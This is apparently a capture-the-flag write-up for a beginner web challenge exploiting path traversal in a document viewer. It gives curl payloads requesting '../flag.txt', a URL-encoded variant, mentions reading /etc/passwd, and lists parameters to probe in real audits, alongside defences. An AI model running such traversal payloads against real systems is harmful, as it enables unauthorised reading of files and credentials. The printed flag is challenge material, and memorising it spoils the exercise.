# dotdotslashflagtxt · web · 100 pts

> **Archive Writeup** — detailed/educational (Markdown only; no `.tex`/`.pdf`, ADR-0003).

**Flag:** `boroCTF{p@th_Tr@v3rs@L_r0Ck5!}`

## Challenge

> A company left their internal document viewer exposed. It only shows approved files... or does it?

Remote: `https://0gil6sh8nlk1.boroctf.com/`

No handout files — purely a remote web challenge.

## Recon

Visiting the root returns a simple "Document Viewer" page. Browsing the app reveals a file-serving
endpoint:

```
GET /view?file=<name>
```

The server reads a file from an internal `docs/` subdirectory and returns its content as plain text.
For example, `/view?file=readme.txt` (or whatever approved filenames exist) works as intended.

The name of the challenge (`../flag.txt`) is itself a hint: it suggests the target file is one
directory above the `docs/` base and that path traversal is in scope.

## Vulnerability / key insight

**Path traversal (CWE-22 / "dot-dot-slash"):** the server naively joins the `file` query parameter to
the `docs/` base path without stripping or validating `..` sequences. This means an attacker can
escape the intended directory and read arbitrary files on the server.

The general technique:

1. The application constructs a path like `base_dir + "/" + user_input`.
2. If `user_input = "../flag.txt"` the resolved path is `base_dir/../flag.txt` = the parent
   directory of `docs/`, which is exactly where `flag.txt` lives.
3. Because no canonicalisation (e.g., `realpath`, `os.path.abspath` + prefix check) is applied,
   the OS happily resolves the `..` and serves the file.

Key indicators to look for in any file-serving endpoint:
- A `?file=`, `?path=`, `?page=`, or similar query parameter that appears to reference a filename.
- No error when you test `?file=../` (it either works or gives a different error than "invalid path").
- Absolute-path variants (`?file=/etc/passwd`) may also work if the code passes the value directly
  to an `open()` call.

Defences (what was missing here):
- Resolve the full path with `realpath`/`abspath` and assert it is still within the intended base.
- Maintain a strict allowlist of file names.
- Never pass raw user input to filesystem APIs.

## Exploitation

### Step 1 — probe the endpoint

```sh
curl -v "https://0gil6sh8nlk1.boroctf.com/view?file=../flag.txt"
```

Response body contains the flag immediately — one level of `..` is sufficient.

### Step 2 — confirm reproducibility (optional but recommended)

URL-encoded variant also works:

```sh
curl -s "https://0gil6sh8nlk1.boroctf.com/view?file=..%2Fflag.txt"
```

Absolute-path LFI also works (`/etc/passwd` returns the passwd file), confirming the server passes
input directly to `open()` with no filtering.

Deeper traversal (`../../`) returns "File not found", which means `flag.txt` sits exactly one
directory above `docs/` — consistent with a layout like:

```
/app/
  flag.txt        ← target
  docs/
    readme.txt    ← "approved" files
```

### Solve script

```sh
#!/bin/sh
# dotdotslashflagtxt — path traversal
curl -s "https://0gil6sh8nlk1.boroctf.com/view?file=../flag.txt"
```

Running this prints:

```
boroCTF{p@th_Tr@v3rs@L_r0Ck5!}
```

## Flag & lesson

```
boroCTF{p@th_Tr@v3rs@L_r0Ck5!}
```

Path traversal is one of the oldest, most reliable web vulnerabilities. Whenever you see a query
parameter that resolves to a filename or path, test `../` immediately — it costs one request. The
challenge title literally spelled out the payload (`../flag.txt`), which is a common convention in
beginner CTFs to hint at the attack vector. In real-world audits, look for `file=`, `path=`,
`template=`, `include=`, `page=`, or `doc=` parameters as primary targets.
